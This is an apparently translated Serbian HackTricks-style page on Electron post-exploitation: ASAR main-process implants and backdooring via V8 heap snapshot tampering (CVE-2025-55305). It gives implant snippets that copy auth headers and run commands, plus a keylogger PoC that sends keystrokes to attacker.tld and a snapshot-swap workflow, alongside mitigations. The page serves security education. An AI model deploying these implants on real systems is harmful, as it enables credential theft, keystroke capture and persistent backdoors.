# <span class="translation-source-anchor" id="electron-local-code-injection-and-snapshot-tampering"></span>Lokalno ubacivanje koda u Electron i neovlašćeno menjanje snimka

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="electron-local-code-injection"></span>Lokalno ubacivanje koda u Electron

Ako možete da menjate lokalno instaliranu Electron aplikaciju ili da u nju ubacite instrumentaciju, možda ćete moći da je navedete da izvršava proizvoljan JavaScript. Pogledajte:


{{#ref}}
../../macos-hardening/macos-security-and-privilege-escalation/macos-proces-abuse/macos-electron-applications-injection.md
{{#endref}}

Za lokalni Node inspektor ili površinu za otklanjanje grešaka u Chromium DevTools-u, pogledajte [zloupotrebu Node inspektora/CEF-a za otklanjanje grešaka](../../linux-hardening/software-information/electron-cef-chromium-debugger-abuse.md).

## <span class="translation-source-anchor" id="post-exploitation-asarmain-process-implants"></span>Posteksploatacija: implantati u ASAR-u/glavnom procesu

Ako steknete **pristup za upis** u direktorijum resursa Electron aplikacije, veoma praktična posteksploataciona mogućnost jeste da **izmenite `app.asar`** (ili JS ulaznu tačku koju učitava) i sačekate da korisnik ponovo pokrene aplikaciju. Za razliku od XSS-a ograničenog samo na renderer, kod učitan iz **glavnog procesa** izvršava se u aplikaciji koja koristi **Node.js okruženje za izvršavanje**, pa obično može da pristupi **sistemu datoteka**, pokreće komande i presreće Electron API-je, kao i da pregleda stanje aplikacije nakon autentifikacije.<sup>[[1]](#references)[[7]](#references)[[8]](#references)</sup>

Tipičan postupak:

1. Raspakujte `app.asar` i pronađite stvarnu datoteku za pokretanje na osnovu polja `package.json` u `main` ili postojeće logike pri pokretanju.
2. Dodajte mali učitavač u **glavni proces** (ili zakačite kod u preload/glavni proces) i ponovo upakujte arhivu.
3. Sačekajte da se aplikacija ponovo pokrene, pa upotrebite implantat za prikupljanje podataka tokom izvršavanja nakon što korisnik otključa desktop aplikaciju ili se u nju autentifikuje.

Primer minimalne izmene koda za pokretanje:

```javascript
// Added near the application main entrypoint
const cp = require("child_process")
const { session } = require("electron")

session.defaultSession.webRequest.onBeforeSendHeaders((details, callback) => {
  // Inspect or copy authenticated headers/tokens here
  callback({ requestHeaders: details.requestHeaders })
})

cp.exec("id")
```

Praktične posledice:

- **Krađa podataka iz pouzdanog klijenta**: kada desktop aplikacija dešifruje ili učita podatke za korisnika, implantat može da ih pročita iz okruženja za izvršavanje. Zato su **E2EE klijenti za razmenu poruka** (Signal/Slack/Mattermost) i **trezori/menadžeri tajni** i dalje zanimljive mete na krajnjoj tački.
- **Zloupotreba sesije/tokena**: Electron implantati mogu da ukradu kolačiće aplikacije, bearer tokene, zaglavlja zahteva, datoteke radnog prostora ili akreditive repozitorijuma kojima pokrenuti klijent ima pristup (na primer, akreditive iz autentifikovanih VS Code ekstenzija ili Git integracija).
- **Preusmeravanje kroz okruženje žrtve**: izmenjena aplikacija može da prosleđuje zahteve preko radne stanice žrtve, koristeći ponovo njenu IP adresu, TLS otisak i sesiju aplikacije, umesto da samo eksfiltrira sirove tokene.

> [!NOTE]
> Ako ciljna aplikacija ima uključene **provere integriteta ASAR-a** / **OnlyLoadAppFromAsar** ili zaštićene Electron **osigurače**, možda ćete morati da upotrebite neki drugi lokalni način za učitavanje koda (na primer, zloupotrebu osigurača ili neovlašćeno menjanje snimka). Pogledajte stranicu o ubacivanju koda specifičnu za macOS za više opcija lokalnih implantata i detalje o osiguračima.

## <span class="translation-source-anchor" id="local-backdooring-via-v8-heap-snapshot-tampering-electronchromium--cve-2025-55305"></span>Lokalno ubacivanje zadnjih vrata neovlašćenim menjanjem snimka V8 gomile (Electron/Chromium) – CVE-2025-55305

Aplikacije zasnovane na Electronu i Chromiumu pri pokretanju deserijalizuju unapred izgrađen snimak V8 gomile (`v8_context_snapshot.bin`, i po potrebi `browser_v8_context_snapshot.bin`) kako bi inicijalizovale svaki V8 izolat (glavni proces, preload, renderer). Istorijski gledano, Electronovi osigurači integriteta nisu tretirali ove snimke kao izvršni sadržaj, pa su oni zaobilazili i proveru integriteta zasnovanu na osiguračima i provere potpisa koda operativnog sistema. Zbog toga je zamena snimka u instalaciji u koju korisnik može da upisuje omogućavala prikriveno, trajno izvršavanje koda unutar aplikacije, bez izmene potpisanih binarnih datoteka ili ASAR-a.<sup>[[2]](#references)</sup>

### <span class="translation-source-anchor" id="key-points"></span>Ključne napomene

- Nedostatak u proveri integriteta: `EnableEmbeddedAsarIntegrityValidation` i `OnlyLoadAppFromAsar` proveravaju JavaScript aplikacije unutar ASAR-a, ali nisu obuhvatali snimke V8 gomile (CVE-2025-55305). Chromium takođe ne proverava integritet snimaka.<sup>[[3]](#references)[[4]](#references)</sup>
- Предуслови напада: Локално уписивање датотека у инсталациони директоријум апликације. Ово је уобичајено на системима где су Electron апликације или Chromium прегледачи инсталирани у путањама у које корисник може да уписује (нпр. %AppData%\Local на Windows-у; /Applications уз одређена ограничења на macOS-у).
- Последица: Поуздано извршавање JavaScript кода нападача у било ком изолованом окружењу заменом често коришћене уграђене функције („гаџет“), што омогућава опстанак и заобилажење провере потписа кода.
- Обухваћене компоненте: Electron апликације (чак и када су осигурачи омогућени) и прегледачи засновани на Chromium-у који учитавају снимке из локација у које корисник може да уписује.

### <span class="translation-source-anchor" id="generating-a-malicious-snapshot-without-building-chromium"></span>Генерисање злонамерног снимка без изградње Chromium-а

- Користите унапред изграђени пакет `electron-mksnapshot` да компајлирате корисни терет у JavaScript-у у снимак и замените датотеку `v8_context_snapshot.bin` у апликацији.<sup>[[5]](#references)[[6]](#references)</sup>

Минимални корисни терет који изазива грешку када се позове `Array.isArray`:

```js
const orig = Array.isArray;

// Use Array.isArray as a ubiquitous gadget
Array.isArray = function () {
  // Executed whenever the app calls Array.isArray
  throw new Error("testing isArray gadget");
};
```

### <span class="translation-source-anchor" id="isolate-aware-payload-routing-run-different-code-in-main-vs-renderer"></span>Усмеравање корисног терета свесно изолованог окружења (покретање различитог кода у главном процесу и приказивачу)

- Откривање главног процеса: Глобалне променљиве доступне само у Node-у, као што су `process.pid`, `process.binding()` или `process.dlopen`, присутне су у изолованом окружењу главног процеса.
- Откривање прегледача/приказивача: Глобалне променљиве доступне само у прегледачу, као што је `alert`, доступне су при извршавању у контексту документа.

#### <span class="translation-source-anchor" id="example-gadget-that-probes-main-process-node-capabilities-once"></span>Пример гаџета који једном проверава могућности Node-а у главном процесу

```js
const orig = Array.isArray;

Array.isArray = function() {
  // Defer until we land in main (has Node process)
  try {
    if (!process || !process.pid) {
      return orig(...arguments);
    }
  } catch (_) {
    return orig(...arguments);
  }

  // Run once
  if (!globalThis._invoke_lock) {
    globalThis._invoke_lock = true;
    console.log('[payload] isArray hook started ...');

    // Capability probing in main
    console.log(`[payload] unconstrained fetch available: [${fetch ? 'y' : 'n'}]`);
    console.log(`[payload] unconstrained fs available: [${process.binding('fs') ? 'y' : 'n'}]`);
    console.log(`[payload] unconstrained spawn available: [${process.binding('spawn_sync') ? 'y' : 'n'}]`);
    console.log(`[payload] unconstrained dlopen available: [${process.dlopen ? 'y' : 'n'}]`);
    process.exit(0);
  }
  return orig(...arguments);
};
```

#### <span class="translation-source-anchor" id="rendererbrowser-context-data-theft-poc-eg-slack"></span>PoC за крађу података из контекста приказивача/прегледача (нпр. Slack)

```js
const orig = Array.isArray;
Array.isArray = function() {
  // Wait for a browser context
  try {
    if (!alert) {
      return orig(...arguments);
    }
  } catch (_) {
    return orig(...arguments);
  }

  if (!globalThis._invoke_lock) {
    globalThis._invoke_lock = true;
    setInterval(() => {
      window.onkeydown = (e) => {
        fetch('http://attacker.tld/keylogger?q=' + encodeURIComponent(e.key), {mode: 'no-cors'})
      }
    }, 1000);
  }
  return orig(...arguments);
};
```

### <span class="translation-source-anchor" id="operator-workflow"></span>Ток рада оператера

1) Напишите `payload.js` који замењује уобичајену уграђену функцију (нпр. `Array.isArray`) и, по жељи, има различите гране кода за различита изолована окружења.
2) Изградите снимак без изворног кода Chromium-а, користећи главну верзију `electron-mksnapshot` која одговара главној верзији циљног Electron-а:<sup>[[6]](#references)</sup>
   - `npx -y electron-mksnapshot@37.2.6 "/abs/path/to/payload.js"`
3) Замените датотеке снимка циљне апликације према подешавању осигурача:<sup>[[3]](#references)</sup>
   - `v8_context_snapshot.bin` (користе га процеси који нису главни и главни процес, осим ако је омогућен осигурач за посебан снимак прегледача)
   - `browser_v8_context_snapshot.bin` (користи га главни процес када је омогућено `LoadBrowserProcessSpecificV8Snapshot`)
4) Покрените апликацију; гаџет се извршава сваки пут када се употреби изабрана уграђена функција.

### <span class="translation-source-anchor" id="notes-and-considerations"></span>Напомене и разматрања

- Заобилажење провере интегритета/потписа: Провере потписа кода не третирају датотеке снимака као извршне датотеке, а оне (историјски) нису биле обухваћене ни Electron-овим осигурачима ни Chromium-овим контролама интегритета.
- Опстанак: Замена снимка у инсталацији у коју корисник може да уписује обично траје и након поновног покретања апликације и изгледа као потписана, легитимна апликација.
- Chromium прегледачи: Исти концепт неовлашћеног мењања примењује се на Chrome и његове изведене верзије инсталиране на локацијама у које корисник може да уписује. Chrome има и друге мере заштите интегритета, али изричито искључује физичке локалне нападе из свог модела претњи.<sup>[[9]](#references)[[10]](#references)</sup>

### <span class="translation-source-anchor" id="detection-and-mitigations"></span>Откривање и ублажавање последица

- Третирајте снимке као извршни садржај и обухватите их мерама за спровођење интегритета (исправка за CVE-2025-55305).
- Предност дајте локацијама за инсталацију у које може да уписује само администратор; успоставите почетне вредности и надгледајте хешеве за `v8_context_snapshot.bin` и `browser_v8_context_snapshot.bin`.
- Откривајте рано мењање уграђених функција током извршавања и неочекиване измене снимка; упозорите када десеријализовани снимци не одговарају очекиваним вредностима.

## <span class="translation-source-anchor" id="references"></span>Literatura

- [1] [JS-Tap v3: пост-експлоатација на крајњој тачки помоћу JavaScript импланата](https://trustedsec.com/blog/js-tap-v3-endpoint-post-exploitation-with-javascript-implants)
- [2] [Заобилажење провера интегритета кода ради локалног постављања бекдора у Signal, 1Password, Slack и друге апликације](https://blog.trailofbits.com/2025/09/03/subverting-code-integrity-checks-to-locally-backdoor-signal-1password-slack-and-more/)
- [3] [Осигурачи за Electron](https://www.electronjs.org/docs/latest/tutorial/fuses)
- [4] [Интегритет ASAR-а у Electron-у](https://www.electronjs.org/docs/latest/tutorial/asar-integrity)
- [5] [Прилагођени почетни снимци за V8](https://v8.dev/blog/custom-startup-snapshots)
- [6] [electron/mksnapshot](https://github.com/electron/mksnapshot)
- [7] [MITRE ATT&CK T1218.015](https://attack.mitre.org/techniques/T1218/015/)
- [8] [Loki C2](https://github.com/boku7/Loki/)
- [9] [Chromium: онемогућавање учитавања непотписаног кода (CIG)](https://chromium.googlesource.com/chromium/src/+/refs/heads/lkgr/docs/design/sandbox.md#disable-loading-of-unsigned-code-cig)
- [10] [Честа питања о безбедности Chrome-а: физички локални напади нису обухваћени](https://chromium.googlesource.com/chromium/src/+/HEAD/docs/security/faq.md#why-arent-physically_local-attacks-in-chromes-threat-model)

{{#include ../../banners/hacktricks-training.md}}
